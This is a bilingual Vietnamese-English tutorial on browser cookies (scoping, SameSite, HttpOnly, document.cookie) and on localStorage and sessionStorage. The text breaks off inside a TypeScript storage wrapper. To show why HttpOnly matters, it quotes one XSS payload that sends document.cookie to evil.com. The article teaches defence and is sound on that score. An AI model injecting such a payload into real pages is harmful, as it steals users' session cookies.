---
title_vi: Cookie, localStorage, sessionStorage
title_en: Cookies, localStorage, sessionStorage
summary_vi: Trình duyệt có nhiều chỗ lưu dữ liệu, mỗi chỗ có phạm vi, thời hạn và rủi ro bảo mật khác nhau. Bài này đi qua cơ chế bên trong của từng loại, từ cách trình duyệt chọn cookie để gửi kèm request, SameSite tính "site" ra sao, cho tới sự kiện storage giữa các tab, quota và câu hỏi kinh điển "lưu token ở đâu?".
summary_en: The browser has several places to store data, each with its own scope, lifetime and security risks. This article walks through how each one works underneath, from how the browser picks which cookies to attach to a request and how SameSite computes a "site", to the storage event between tabs, quotas, and the classic question "where do you store the token?".
tags: browser, storage, cookie, security, interview
---

:::vi
## 1. Vấn đề cần giải quyết

HTTP là giao thức **không trạng thái (stateless)**: mỗi request độc lập, server không tự nhớ request trước đến từ ai. Trong khi đó, một trang web cần nhớ rất nhiều thứ: người dùng đã đăng nhập chưa, giỏ hàng có gì, theme sáng hay tối, bản nháp form đang gõ dở.

Có hai hướng để "nhớ":

- **Để trình duyệt tự mang trạng thái lên server** ở mỗi request. Đó là **cookie**: server bảo trình duyệt "giữ cái này", trình duyệt tự gửi lại trong các request sau. Code JS không cần làm gì.
- **Để JavaScript tự lưu ở phía client** và tự quyết định khi nào dùng. Đó là **Web Storage** (`localStorage`, `sessionStorage`) và **IndexedDB**. Dữ liệu ở đây không bao giờ tự đi lên server.

Khác biệt "tự động gửi" và "chỉ JS đọc" nghe nhỏ, nhưng nó quyết định gần như mọi thứ phía sau: kích thước request, loại tấn công bạn phải phòng (CSRF hay XSS), và việc server có biết dữ liệu đó khi render trang hay không. Chọn sai thì hậu quả có thể là lộ token qua XSS, mọi request phình to vì cookie, hoặc mất dữ liệu của người dùng.
:::
:::en
## 1. The problem

HTTP is **stateless**: each request stands alone, and the server doesn't remember who sent the previous one. Yet a web page needs to remember plenty: whether the user is logged in, what's in the cart, light or dark theme, a half-written form draft.

There are two ways to "remember":

- **Let the browser carry state to the server** on every request. That's a **cookie**: the server tells the browser "keep this", and the browser sends it back on later requests. Your JS doesn't have to do anything.
- **Let JavaScript store data on the client** and decide when to use it. That's **Web Storage** (`localStorage`, `sessionStorage`) and **IndexedDB**. Data there never travels to the server on its own.

The difference between "sent automatically" and "only JS reads it" sounds minor, but it drives almost everything else: request size, which attack you must defend against (CSRF or XSS), and whether the server knows the data when it renders the page. Choose wrongly and you might leak a token through XSS, bloat every request with cookies, or lose user data.
:::

:::vi
## 2. Bản đồ: dữ liệu nằm ở đâu, ai chạm được vào

Trước khi vào từng loại, hãy nhìn tổng thể. Trình duyệt giữ một **cookie jar** (kho cookie) dùng chung cho mọi tab, được tầng network dùng để gắn header `Cookie` vào request. Web Storage và IndexedDB thì được chia theo **origin**, và chỉ code JS chạy trong origin đó mới truy cập được.

**Origin** = scheme + host + port. `https://shop.com` và `http://shop.com` là hai origin khác nhau; `https://shop.com:8080` cũng là một origin khác. localStorage của origin này không đọc được từ origin kia. Cookie thì dùng quy tắc phạm vi riêng (domain + path), lỏng hơn origin, như ta sẽ thấy ở phần 4.

Sơ đồ dưới đây cho thấy hai con đường: cookie đi qua tầng network và có thể bị chặn khỏi JS bằng `HttpOnly`; còn Web Storage chỉ nằm trong tầm tay của JS, không liên quan gì tới network.
:::
:::en
## 2. Map: where data lives and who can touch it

Before going into each type, look at the big picture. The browser keeps one **cookie jar** shared by all tabs, which the network layer uses to attach the `Cookie` header to requests. Web Storage and IndexedDB are partitioned by **origin**, and only JS running in that origin can access them.

**Origin** = scheme + host + port. `https://shop.com` and `http://shop.com` are different origins; `https://shop.com:8080` is yet another. One origin's localStorage can't be read from another. Cookies use their own scoping rules (domain + path), looser than origins, as we'll see in section 4.

The diagram below shows the two paths: cookies go through the network layer and can be hidden from JS with `HttpOnly`; Web Storage is only within reach of JS and has nothing to do with the network.
:::

```mermaid
flowchart LR
    Server["Server"]
    subgraph Browser["Browser"]
        Net["Network layer"]
        Jar["Cookie jar (all tabs)"]
        subgraph Origin["Origin https://shop.com"]
            JS["Page JavaScript"]
            LS["localStorage (shared by tabs)"]
            SS["sessionStorage (per tab)"]
            IDB["IndexedDB (async)"]
        end
    end
    Server -- "Set-Cookie" --> Net
    Net -- "store" --> Jar
    Jar -- "attach Cookie header" --> Net
    Net -- "request" --> Server
    JS -- "document.cookie (not HttpOnly)" --> Jar
    JS --> LS
    JS --> SS
    JS --> IDB
```

| | Cookie | localStorage | sessionStorage | IndexedDB |
|---|---|---|---|---|
| Dung lượng / Capacity | Khoảng 4KB mỗi cookie / About 4KB per cookie | Thường vài MB mỗi origin / Usually a few MB per origin | Tương tự localStorage / Similar to localStorage | Lớn, theo quota / Large, quota-based |
| Gửi kèm request / Sent with requests | ✅ Tự động / Automatically | ❌ | ❌ | ❌ |
| Thời hạn / Lifetime | `Expires`/`Max-Age`, hoặc hết phiên / or end of session | Đến khi bị xoá / Until cleared | Đến khi đóng tab / Until the tab closes | Đến khi bị xoá / Until cleared |
| Phạm vi / Scope | Domain + path | Origin | Origin + tab | Origin |
| JS đọc được / Readable by JS | Có, trừ `HttpOnly` / Yes, unless `HttpOnly` | ✅ | ✅ | ✅ |
| API | Chuỗi `document.cookie` / `document.cookie` string | Đồng bộ / Synchronous | Đồng bộ / Synchronous | Bất đồng bộ / Asynchronous |

:::vi
Các con số dung lượng là mức gần đúng thường gặp. Đặc tả cookie (RFC 6265) chỉ yêu cầu trình duyệt hỗ trợ **ít nhất** 4096 byte mỗi cookie và ít nhất 50 cookie mỗi domain; mỗi trình duyệt có giới hạn thực tế riêng. Đừng thiết kế sát giới hạn.
:::
:::en
The capacity numbers are typical approximations. The cookie spec (RFC 6265) only requires browsers to support **at least** 4096 bytes per cookie and at least 50 cookies per domain; each browser has its own actual limits. Don't design close to them.
:::

:::vi
## 3. Vòng đời của một cookie, từng bước

Cookie không phải "biến lưu trên trình duyệt" theo nghĩa thông thường. Nó là một **bản ghi** trong cookie jar, gồm tên, giá trị và một bộ thuộc tính. Hãy theo dõi một cookie session từ lúc sinh ra tới lúc được dùng:

1. **Người dùng gửi form đăng nhập** `POST https://shop.com/login`. Request này chưa có cookie session.
2. **Server kiểm tra mật khẩu**, tạo một session trong database (ví dụ id `abc123`), rồi trả response có header:
   `Set-Cookie: sid=abc123; HttpOnly; Secure; SameSite=Lax; Path=/; Max-Age=604800`
3. **Tầng network của trình duyệt parse header** này *trước khi* JS của trang thấy response. Nó kiểm tra: response đến qua HTTPS không (cần cho `Secure`)? Thuộc tính `Domain` nếu có có hợp lệ với host hiện tại không? Nếu hợp lệ, nó ghi vào cookie jar một bản ghi: tên `sid`, giá trị `abc123`, domain `shop.com` (host-only vì không có `Domain`), path `/`, hết hạn sau 7 ngày, cờ `HttpOnly`, `Secure`, `SameSite=Lax`.
4. **Một request mới bắt đầu**, ví dụ trang gọi `fetch('/api/cart')` hoặc tải một ảnh. Trước khi gửi, tầng network duyệt cookie jar và **chọn ra những cookie khớp** với URL và ngữ cảnh của request (thuật toán ở phần 4).
5. **Trình duyệt ghép các cookie khớp** thành một header duy nhất: `Cookie: sid=abc123; theme=dark`. Lưu ý chỉ có cặp tên=giá trị được gửi, các thuộc tính (`Path`, `Max-Age`...) không bao giờ được gửi lên server.
6. **Server đọc `sid`**, tra session trong database, biết đây là ai.
7. **Cookie hết hạn hoặc bị ghi đè.** Khi quá hạn `Max-Age`, trình duyệt xoá bản ghi. Khi đăng xuất, server gửi lại `Set-Cookie: sid=; Max-Age=0; Path=/` để xoá.

Hai điểm rút ra. Một là JS của trang không tham gia vào bất kỳ bước nào từ 3 tới 6; mọi thứ xảy ra trong tầng network. Đó là lý do `HttpOnly` khả thi: trình duyệt vẫn dùng cookie bình thường, chỉ là không đưa nó cho JS. Hai là cookie được gắn vào **mọi** request khớp, kể cả request ảnh hay request do trang khác kích hoạt. Tính chất "tự động" này vừa tiện vừa là gốc rễ của tấn công CSRF.
:::
:::en
## 3. The lifecycle of a cookie, step by step

A cookie isn't a "variable stored in the browser" in the usual sense. It's a **record** in the cookie jar: a name, a value and a set of attributes. Let's follow a session cookie from birth to use:

1. **The user submits the login form**: `POST https://shop.com/login`. This request has no session cookie yet.
2. **The server checks the password**, creates a session in its database (say id `abc123`), and responds with the header:
   `Set-Cookie: sid=abc123; HttpOnly; Secure; SameSite=Lax; Path=/; Max-Age=604800`
3. **The browser's network layer parses this header** *before* the page's JS sees the response. It checks: did the response arrive over HTTPS (needed for `Secure`)? Is the `Domain` attribute, if any, valid for the current host? If everything's valid, it writes a record to the cookie jar: name `sid`, value `abc123`, domain `shop.com` (host-only, since there's no `Domain`), path `/`, expiring in 7 days, flags `HttpOnly`, `Secure`, `SameSite=Lax`.
4. **A new request starts**, say the page calls `fetch('/api/cart')` or loads an image. Before sending it, the network layer scans the cookie jar and **selects the cookies that match** the request's URL and context (algorithm in section 4).
5. **The browser joins the matching cookies** into one header: `Cookie: sid=abc123; theme=dark`. Only the name=value pairs are sent; attributes (`Path`, `Max-Age`...) never go to the server.
6. **The server reads `sid`**, looks up the session in its database, and knows who this is.
7. **The cookie expires or is overwritten.** Once `Max-Age` passes, the browser deletes the record. On logout, the server sends `Set-Cookie: sid=; Max-Age=0; Path=/` to delete it.

Two takeaways. First, the page's JS takes no part in steps 3 to 6; it all happens in the network layer. That's what makes `HttpOnly` possible: the browser still uses the cookie normally, it just doesn't hand it to JS. Second, the cookie is attached to **every** matching request, including image requests and requests triggered by other sites. That "automatic" behavior is both convenient and the root of CSRF attacks.
:::

```mermaid
sequenceDiagram
    participant U as Page JS
    participant B as Browser network layer
    participant J as Cookie jar
    participant S as Server shop.com
    U->>B: POST /login
    B->>S: request without sid
    S-->>B: 200 with Set-Cookie sid=abc123 HttpOnly
    B->>J: validate attributes and store record
    B-->>U: response (Set-Cookie hidden from JS)
    U->>B: fetch /api/cart
    B->>J: which cookies match this URL and context
    J-->>B: sid=abc123
    B->>S: GET /api/cart with Cookie sid=abc123
    S-->>B: cart of this user
```

:::vi
## 4. Trình duyệt quyết định gửi cookie nào: Domain, Path, Secure, Expires

Ở bước 4 phía trên, với mỗi cookie trong jar, trình duyệt lần lượt kiểm tra các điều kiện. Chỉ cookie qua được **tất cả** mới được gửi:

1. **Còn hạn?** Cookie có `Max-Age` hoặc `Expires` đã qua thì bị bỏ (và xoá). Nếu có cả hai, `Max-Age` thắng. Không có cả hai thì là **session cookie**, sống tới khi phiên trình duyệt kết thúc (tính năng "khôi phục phiên" của một số trình duyệt có thể giữ nó lại lâu hơn).
2. **Domain khớp?**
   - Cookie **không có** thuộc tính `Domain` là **host-only**: chỉ gửi cho đúng host đã đặt nó. Cookie do `shop.com` đặt sẽ không được gửi tới `api.shop.com`.
   - Cookie có `Domain=shop.com` được gửi cho `shop.com` **và mọi subdomain** (`api.shop.com`, `blog.shop.com`). Nghe ngược đời nhưng đúng: thêm `Domain` làm phạm vi **rộng hơn**, không hẹp hơn.
   - Một host chỉ được đặt `Domain` là chính nó hoặc domain cha của nó. `shop.com` không thể đặt cookie cho `bank.com`, và trình duyệt từ chối `Domain` là một "public suffix" như `com` hay `co.uk`, để một site không thể rải cookie cho mọi site khác.
3. **Path khớp?** `Path=/app` khớp `/app`, `/app/`, `/app/orders`, nhưng **không** khớp `/application`, vì so khớp theo ranh giới dấu `/`. Path chỉ là bộ lọc để giảm cookie thừa, **không phải** ranh giới bảo mật: trang ở path khác cùng origin vẫn có thể đọc cookie đó qua một iframe cùng origin.
4. **Secure?** Cookie có `Secure` chỉ gửi qua HTTPS. Trình duyệt hiện đại còn không cho trang HTTP đặt cookie có cờ `Secure` hay ghi đè cookie `Secure` đã có (localhost thường được ngoại lệ để tiện phát triển).
5. **SameSite cho phép trong ngữ cảnh này?** Phần 5 sẽ đi sâu.

Một chi tiết hay gây bug: **danh tính của một cookie là bộ ba (tên, domain, path)**, không chỉ tên. Bạn có thể có hai cookie cùng tên `theme`, một với `Path=/` và một với `Path=/settings`. Ở trang `/settings`, cả hai cùng được gửi: `Cookie: theme=light; theme=dark` (cookie có path dài hơn thường đứng trước). Server đọc cái nào là tuỳ framework. Đây cũng là lý do muốn xoá cookie thì phải ghi đè với **đúng** `Path` và `Domain` lúc tạo, nếu không bạn chỉ tạo thêm một cookie mới đã hết hạn còn cookie cũ vẫn nằm đó.

Bảng dưới đây áp dụng các quy tắc cho ba cookie với những request khác nhau.
:::
:::en
## 4. How the browser decides which cookies to send: Domain, Path, Secure, Expires

At step 4 above, the browser checks each cookie in the jar against a series of conditions. Only cookies that pass **all** of them are sent:

1. **Not expired?** A cookie whose `Max-Age` or `Expires` has passed is dropped (and deleted). If both are present, `Max-Age` wins. With neither, it's a **session cookie** that lives until the browser session ends (some browsers' "restore session" feature can keep it longer).
2. **Domain matches?**
   - A cookie **without** a `Domain` attribute is **host-only**: sent only to the exact host that set it. A cookie set by `shop.com` won't be sent to `api.shop.com`.
   - A cookie with `Domain=shop.com` is sent to `shop.com` **and every subdomain** (`api.shop.com`, `blog.shop.com`). Counterintuitive but true: adding `Domain` makes the scope **wider**, not narrower.
   - A host may only set `Domain` to itself or a parent domain. `shop.com` can't set a cookie for `bank.com`, and browsers reject a `Domain` that's a "public suffix" such as `com` or `co.uk`, so one site can't spray cookies onto every other site.
3. **Path matches?** `Path=/app` matches `/app`, `/app/`, `/app/orders`, but **not** `/application`, because matching respects `/` boundaries. Path is just a filter to cut down on unneeded cookies, **not** a security boundary: a page on another path of the same origin can still read the cookie through a same-origin iframe.
4. **Secure?** A `Secure` cookie is only sent over HTTPS. Modern browsers also won't let an HTTP page set a cookie with the `Secure` flag or overwrite an existing `Secure` cookie (localhost is usually exempt for development).
5. **Does SameSite allow it in this context?** Section 5 goes deep.

A detail that causes real bugs: **a cookie's identity is the triple (name, domain, path)**, not just the name. You can have two cookies named `theme`, one with `Path=/` and one with `Path=/settings`. On `/settings`, both are sent: `Cookie: theme=light; theme=dark` (cookies with longer paths usually come first). Which one the server reads depends on the framework. It's also why deleting a cookie requires overwriting it with the **same** `Path` and `Domain` it was created with; otherwise you just create a new, already-expired cookie while the old one stays put.

The table below applies these rules to three cookies across different requests.
:::

| Cookie | `GET https://shop.com/` | `GET https://api.shop.com/x` | `GET https://shop.com/app/orders` | `GET http://shop.com/` |
|---|---|---|---|---|
| `a=1` (host-only, `Path=/`, `Secure`) | ✅ | ❌ host-only | ✅ | ❌ not HTTPS |
| `b=2; Domain=shop.com; Path=/` | ✅ | ✅ subdomain | ✅ | ✅ |
| `c=3; Path=/app` (host-only) | ❌ path | ❌ host-only | ✅ | ✅ |

:::vi
Để siết chặt phạm vi, có hai **cookie prefix** mà trình duyệt kiểm tra khi lưu:
- `__Secure-`: cookie có tên bắt đầu bằng tiền tố này chỉ được chấp nhận nếu có cờ `Secure` và đến từ trang HTTPS.
- `__Host-`: yêu cầu `Secure`, **không** có `Domain` và `Path=/`. Kết quả là cookie bị khoá vào đúng một host, subdomain không thể ghi đè nó. Đây là lựa chọn tốt cho cookie session.
:::
:::en
To tighten scope, there are two **cookie prefixes** the browser enforces when storing:
- `__Secure-`: a cookie whose name starts with this prefix is only accepted if it has the `Secure` flag and comes from an HTTPS page.
- `__Host-`: requires `Secure`, **no** `Domain`, and `Path=/`. The cookie is locked to exactly one host, and subdomains can't overwrite it. A good choice for session cookies.
:::

```http
Set-Cookie: __Host-sid=abc123; HttpOnly; Secure; SameSite=Lax; Path=/; Max-Age=604800
```

:::vi
## 5. SameSite: "site" là gì và cookie đi theo ngữ cảnh nào

`SameSite` trả lời câu hỏi: request này có phải do **một site khác** khởi tạo không, và nếu có thì có gửi cookie không. Để hiểu, trước hết phải phân biệt **site** với **origin**:

- **Origin** = scheme + host + port, rất chặt.
- **Site** = scheme + **registrable domain** (còn gọi là eTLD+1: phần public suffix cộng thêm một nhãn). `https://shop.com`, `https://api.shop.com` và `https://blog.shop.com` là ba origin khác nhau nhưng **cùng một site** (`https://shop.com`). Còn `https://shop.github.io` và `https://evil.github.io` là **hai site khác nhau**, vì `github.io` nằm trong danh sách public suffix. Các trình duyệt hiện đại tính cả scheme vào site ("schemeful same-site"), nên `http://shop.com` và `https://shop.com` được coi là khác site.

Một request là **cross-site** khi site của trang khởi tạo request khác với site của URL đích. Khi đó trình duyệt áp dụng giá trị `SameSite`:

1. **`Strict`:** không bao giờ gửi cookie trong request cross-site, kể cả khi người dùng bấm một link từ email hay từ Google để vào trang của bạn. Hệ quả: người dùng đến từ link ngoài sẽ thấy như chưa đăng nhập ở request đầu tiên.
2. **`Lax`:** không gửi trong request cross-site **chạy nền** (fetch, ảnh, iframe, form POST), nhưng **vẫn gửi** khi đó là **điều hướng top-level với method an toàn** như GET: bấm link, gõ URL. Người dùng bấm link từ email vẫn vào trang ở trạng thái đã đăng nhập.
3. **`None`:** luôn gửi, nhưng **bắt buộc kèm `Secure`**, nếu không trình duyệt từ chối lưu cookie. Dùng cho cookie phải hoạt động khi trang của bạn bị nhúng ở site khác (widget, iframe thanh toán).
4. **Không khai báo:** các trình duyệt dựa trên Chromium mặc định coi là `Lax` ("Lax by default"). Các trình duyệt khác có thể xử lý khác, nên **hãy luôn khai báo rõ ràng** thay vì dựa vào mặc định.

Vì sao `Lax` đủ chặn phần lớn CSRF? Tấn công CSRF kinh điển là một trang độc tự submit form `POST` tới site của bạn để thực hiện hành động thay người dùng. Với `Lax`, request cross-site dạng POST không mang cookie, nên server thấy một request chưa đăng nhập. Điều kiện đi kèm là: **request GET không được thay đổi dữ liệu**, vì GET top-level vẫn mang cookie.

Một giới hạn quan trọng: SameSite chỉ phân biệt **site**, không phân biệt origin. Nếu `blog.shop.com` bị chiếm quyền, request từ đó tới `shop.com` vẫn là same-site và mang đủ cookie. SameSite là một lớp phòng thủ, không thay thế CSRF token ở những hệ thống có nhiều subdomain kém tin cậy.

Sơ đồ dưới đây tóm lại quyết định cho một cookie đã qua được các kiểm tra domain, path, Secure và hạn dùng.
:::
:::en
## 5. SameSite: what a "site" is and which contexts carry the cookie

`SameSite` answers the question: was this request initiated by **another site**, and if so, should the cookie be sent? To understand it, first separate **site** from **origin**:

- **Origin** = scheme + host + port, very strict.
- **Site** = scheme + **registrable domain** (also called eTLD+1: the public suffix plus one label). `https://shop.com`, `https://api.shop.com` and `https://blog.shop.com` are three different origins but **one site** (`https://shop.com`). Meanwhile `https://shop.github.io` and `https://evil.github.io` are **two different sites**, because `github.io` is on the public suffix list. Modern browsers include the scheme in the site ("schemeful same-site"), so `http://shop.com` and `https://shop.com` count as different sites.

A request is **cross-site** when the site of the page that initiated it differs from the site of the target URL. In that case the browser applies the `SameSite` value:

1. **`Strict`:** never sends the cookie on cross-site requests, not even when the user clicks a link in an email or on Google to reach your site. Consequence: users arriving from an external link look logged out on that first request.
2. **`Lax`:** not sent on cross-site **background** requests (fetch, images, iframes, form POSTs), but **still sent** on a **top-level navigation with a safe method** such as GET: clicking a link, typing the URL. A user clicking a link in an email lands on your page logged in.
3. **`None`:** always sent, but it **requires `Secure`**; otherwise the browser refuses to store the cookie. Used for cookies that must work when your page is embedded on another site (widgets, payment iframes).
4. **Not specified:** Chromium-based browsers treat it as `Lax` ("Lax by default"). Other browsers may behave differently, so **always set it explicitly** rather than relying on the default.

Why does `Lax` stop most CSRF? The classic CSRF attack is a malicious page auto-submitting a `POST` form to your site to perform an action as the user. With `Lax`, a cross-site POST carries no cookie, so the server sees an unauthenticated request. The condition that comes with it: **GET requests must not change data**, because top-level GETs still carry the cookie.

One important limit: SameSite only distinguishes **sites**, not origins. If `blog.shop.com` is compromised, requests from it to `shop.com` are still same-site and carry every cookie. SameSite is one layer of defence, not a replacement for CSRF tokens on systems with many less-trusted subdomains.

The diagram below summarizes the decision for a cookie that has already passed the domain, path, Secure and expiry checks.
:::

```mermaid
flowchart TD
    A["Cookie passed domain, path, Secure, expiry checks"] --> B{"Request initiator same site as target?"}
    B -- "Yes" --> SEND["Send cookie"]
    B -- "No, cross-site" --> C{"SameSite value"}
    C -- "None (with Secure)" --> SEND
    C -- "Strict" --> DROP["Do not send"]
    C -- "Lax or unset in Chromium" --> D{"Top-level navigation with safe method like GET?"}
    D -- "Yes" --> SEND
    D -- "No: fetch, img, iframe, form POST" --> DROP
```

| Ngữ cảnh / Context (trang ở / page on `evil.com`, đích / target `shop.com`) | `Strict` | `Lax` | `None; Secure` |
|---|---|---|---|
| Bấm link `<a href>` / Clicking an `<a href>` link | ❌ | ✅ | ✅ |
| Form `GET` top-level / Top-level form `GET` | ❌ | ✅ | ✅ |
| Form `POST` tự submit / Auto-submitted form `POST` | ❌ | ❌ | ✅ |
| `fetch` với / with `credentials: 'include'` | ❌ | ❌ | ✅ |
| `<img src>`, `<iframe src>` | ❌ | ❌ | ✅ |
| Request từ / Request from `api.shop.com` (same-site) | ✅ | ✅ | ✅ |

:::vi
## 6. HttpOnly và document.cookie: JS nhìn thấy gì

`document.cookie` là một API khá kỳ lạ, và hiểu cơ chế của nó giúp tránh nhiều lỗi:

- **Đọc** `document.cookie` trả về **một chuỗi** gồm tất cả cookie khớp với trang hiện tại mà **không có** `HttpOnly`, dạng `a=1; b=2`. Không có thuộc tính nào, không biết cookie nào hết hạn khi nào. Muốn lấy một giá trị, bạn phải tự tách chuỗi.
- **Gán** `document.cookie = 'theme=dark; Max-Age=31536000; Path=/'` **không** ghi đè toàn bộ chuỗi. Nó là một setter đặc biệt: mỗi lần gán chỉ tạo hoặc cập nhật **một** cookie, theo đúng cú pháp của `Set-Cookie`. Các cookie khác giữ nguyên.
- Cookie `HttpOnly` **vô hình** với JS: không đọc được, và JS cũng không thể ghi đè hay tạo cookie `HttpOnly`. Chỉ server đặt được nó qua `Set-Cookie`.

Vì sao `HttpOnly` quan trọng? Giả sử trang của bạn có lỗ hổng XSS, kẻ tấn công chèn được đoạn `fetch('https://evil.com/?c=' + document.cookie)`. Không có `HttpOnly`, session id bị gửi đi, và kẻ tấn công dùng nó từ máy của họ cho tới khi session hết hạn, kể cả sau khi bạn vá lỗ hổng. Có `HttpOnly`, chuỗi `document.cookie` không chứa session id, nên không có gì để lấy. Kẻ tấn công vẫn có thể gửi request **ngay trên trang** khi người dùng còn mở trang (trình duyệt tự gắn cookie), nhưng không mang được session đi nơi khác. Thiệt hại bị giới hạn trong thời gian và phạm vi hơn nhiều.

Các trình duyệt hiện đại còn có API bất đồng bộ **Cookie Store** (`cookieStore.get/set`) dễ dùng hơn, nhưng mức hỗ trợ chưa đồng đều giữa các trình duyệt, nên hãy kiểm tra trước khi dùng.
:::
:::en
## 6. HttpOnly and document.cookie: what JS sees

`document.cookie` is a rather odd API, and understanding how it works prevents many bugs:

- **Reading** `document.cookie` returns **one string** containing every cookie that matches the current page and **isn't** `HttpOnly`, in the form `a=1; b=2`. No attributes, no idea when anything expires. To get one value you have to split the string yourself.
- **Assigning** `document.cookie = 'theme=dark; Max-Age=31536000; Path=/'` does **not** overwrite the whole string. It's a special setter: each assignment creates or updates **one** cookie, using the same syntax as `Set-Cookie`. Other cookies stay untouched.
- `HttpOnly` cookies are **invisible** to JS: they can't be read, and JS can't overwrite or create an `HttpOnly` cookie either. Only the server can set one via `Set-Cookie`.

Why does `HttpOnly` matter? Suppose your page has an XSS hole and an attacker injects `fetch('https://evil.com/?c=' + document.cookie)`. Without `HttpOnly`, the session id is sent away, and the attacker uses it from their own machine until the session expires, even after you patch the hole. With `HttpOnly`, the `document.cookie` string doesn't contain the session id, so there's nothing to take. The attacker can still send requests **from within the page** while the user has it open (the browser attaches the cookie), but can't carry the session elsewhere. The damage is far more limited in time and scope.

Modern browsers also have the async **Cookie Store API** (`cookieStore.get/set`), which is nicer to use, but support is uneven across browsers, so check before relying on it.
:::

```js
// Reading: one string with all non-HttpOnly cookies for this page
document.cookie // 'theme=dark; lang=vi'   (no sid: it is HttpOnly)

// Writing: each assignment sets ONE cookie, others are untouched
document.cookie = 'theme=light; Max-Age=31536000; Path=/; SameSite=Lax'

function getCookie(name) {
  return document.cookie
    .split('; ')
    .find((pair) => pair.startsWith(name + '='))
    ?.slice(name.length + 1)
}

// Deleting: overwrite with the SAME Path (and Domain) and an expiry in the past
document.cookie = 'theme=; Max-Age=0; Path=/'
// ❌ This creates a different cookie (Path=/settings) and leaves the original alone
document.cookie = 'theme=; Max-Age=0; Path=/settings'
```

:::vi
## 7. Web Storage bên trong: localStorage và sessionStorage

Hai API giống hệt nhau: `setItem`, `getItem`, `removeItem`, `clear`, `key(i)`, `length`. Khác nhau ở chỗ chúng trỏ tới **storage area** (vùng lưu trữ) nào.

**localStorage.** Mỗi origin có **một** vùng localStorage, dùng chung cho mọi tab và cửa sổ của origin đó, và được ghi xuống đĩa. Khi tab A gọi `setItem`, tab B cùng origin gọi `getItem` ngay sau đó sẽ thấy giá trị mới.

**sessionStorage.** Vùng lưu trữ gắn với cặp **(tab, origin)**. Cụ thể:
1. Mở `https://shop.com` ở tab 1: trình duyệt tạo một vùng sessionStorage cho tab 1 + origin này.
2. Reload hay điều hướng qua lại trong tab 1: vẫn vùng đó, dữ liệu còn nguyên.
3. Mở `https://shop.com` ở tab 2 bằng cách gõ URL: một vùng **mới, trống**.
4. Khi một tab mới được mở **từ** tab hiện tại (ví dụ qua `window.open` hoặc chức năng nhân bản tab), trình duyệt có thể **sao chép** sessionStorage hiện có sang vùng mới. Sau thời điểm đó hai vùng độc lập: sửa bên này không ảnh hưởng bên kia. Chi tiết trường hợp nào được sao chép khác nhau giữa các trình duyệt.
5. Đóng tab 1: vùng sessionStorage của nó bị huỷ.

**Chỉ lưu chuỗi.** `setItem(key, value)` chuyển `value` thành chuỗi bằng `String(value)` trước khi lưu. Đó là nguồn gốc của hàng loạt bug:
:::
:::en
## 7. Web Storage underneath: localStorage and sessionStorage

The two APIs are identical: `setItem`, `getItem`, `removeItem`, `clear`, `key(i)`, `length`. They differ in which **storage area** they point to.

**localStorage.** Each origin has **one** localStorage area, shared by all tabs and windows of that origin and persisted to disk. When tab A calls `setItem`, tab B of the same origin calling `getItem` right after sees the new value.

**sessionStorage.** The storage area is tied to the pair **(tab, origin)**. Specifically:
1. Open `https://shop.com` in tab 1: the browser creates a sessionStorage area for tab 1 + this origin.
2. Reload or navigate back and forth in tab 1: same area, data intact.
3. Open `https://shop.com` in tab 2 by typing the URL: a **new, empty** area.
4. When a new tab is opened **from** the current one (e.g. via `window.open` or duplicating the tab), the browser may **copy** the existing sessionStorage into the new area. From then on the two are independent: changes on one side don't affect the other. Exactly which cases get copied varies between browsers.
5. Close tab 1: its sessionStorage area is destroyed.

**Strings only.** `setItem(key, value)` converts `value` to a string with `String(value)` before storing it. That's the source of a whole family of bugs:
:::

| Code | Giá trị lưu / Stored value | `getItem` trả về / returns |
|---|---|---|
| `setItem('n', 5)` | `"5"` | `"5"` (chuỗi / string, `"5" + 1 === "51"`) |
| `setItem('ok', false)` | `"false"` | `"false"` (truthy!) |
| `setItem('user', { id: 1 })` | `"[object Object]"` | `"[object Object]"` |
| `setItem('x', null)` | `"null"` | `"null"` |
| `setItem('user', JSON.stringify({ id: 1 }))` | `'{"id":1}'` | `JSON.parse(...)` → `{ id: 1 }` |
| `getItem('missing')` | | `null` |

:::vi
**API đồng bộ, và vì sao.** Web Storage ra đời sớm, với mục tiêu đơn giản: đọc ghi như một object. Cái giá là `getItem`/`setItem` chạy **đồng bộ trên main thread**. Trình duyệt thường nạp dữ liệu của origin vào bộ nhớ và ghi xuống đĩa ở phía sau, nên các lệnh nhỏ rất nhanh. Nhưng lần truy cập đầu tiên có thể phải đọc đĩa, và việc `JSON.stringify` một object lớn ở mỗi lần gõ phím thì chiếm thẳng thời gian của main thread (xem [event loop](#/frontend/junior/event-loop) để hiểu vì sao việc này làm giao diện giật). Quy tắc thực tế: giữ dữ liệu trong localStorage nhỏ, ghi có debounce, và dùng IndexedDB cho dữ liệu lớn.

**Có thể ném lỗi.** Ghi vượt quota ném `QuotaExceededError`. Người dùng có thể tắt lưu trữ trong cài đặt, khiến ngay cả việc truy cập `localStorage` cũng ném lỗi. Một số phiên bản Safari cũ ở chế độ riêng tư từng ném lỗi ngay khi `setItem`. Ở chế độ ẩn danh của phần lớn trình duyệt, dữ liệu chỉ sống tới khi đóng phiên ẩn danh. Vì vậy mọi truy cập nên được bọc `try/catch` và có giá trị dự phòng.

**Không có thời hạn.** localStorage không tự hết hạn. Nếu cần, bạn tự lưu kèm timestamp và kiểm tra khi đọc, như wrapper dưới đây.
:::
:::en
**A synchronous API, and why.** Web Storage came early, with a simple goal: read and write like an object. The price is that `getItem`/`setItem` run **synchronously on the main thread**. Browsers typically load an origin's data into memory and persist to disk in the background, so small operations are very fast. But the first access may have to hit the disk, and `JSON.stringify`-ing a large object on every keystroke takes main-thread time directly (see the [event loop](#/frontend/junior/event-loop) for why that makes the UI janky). Practical rule: keep localStorage data small, debounce writes, and use IndexedDB for large data.

**It can throw.** Writing beyond the quota throws `QuotaExceededError`. Users can disable storage in their settings, so that even accessing `localStorage` throws. Some older Safari versions in private mode threw on any `setItem`. In most browsers' private/incognito mode, data only lives until the private session closes. So every access should be wrapped in `try/catch` with a fallback.

**No expiry.** localStorage never expires on its own. If you need expiry, store a timestamp alongside the value and check it on read, as in the wrapper below.
:::

```ts
// A small safe wrapper with JSON, expiry and graceful failure
export const storage = {
  get<T>(key: string, fallback: T): T {
    try {
      const raw = localStorage.getItem(key)
      if (raw === null) return fallback
      const { value, expiresAt } = JSON.parse(raw)
      if (expiresAt && Date.now() > expiresAt) {
        localStorage.removeItem(key)
        return fallback
      }
      return value as T // ⚠️ still untrusted: the user can edit it in DevTools
    } catch {
      return fallback // corrupted JSON or storage disabled
    }
  },
  set(key: string, value: unknown, ttlMs?: number) {
    try {
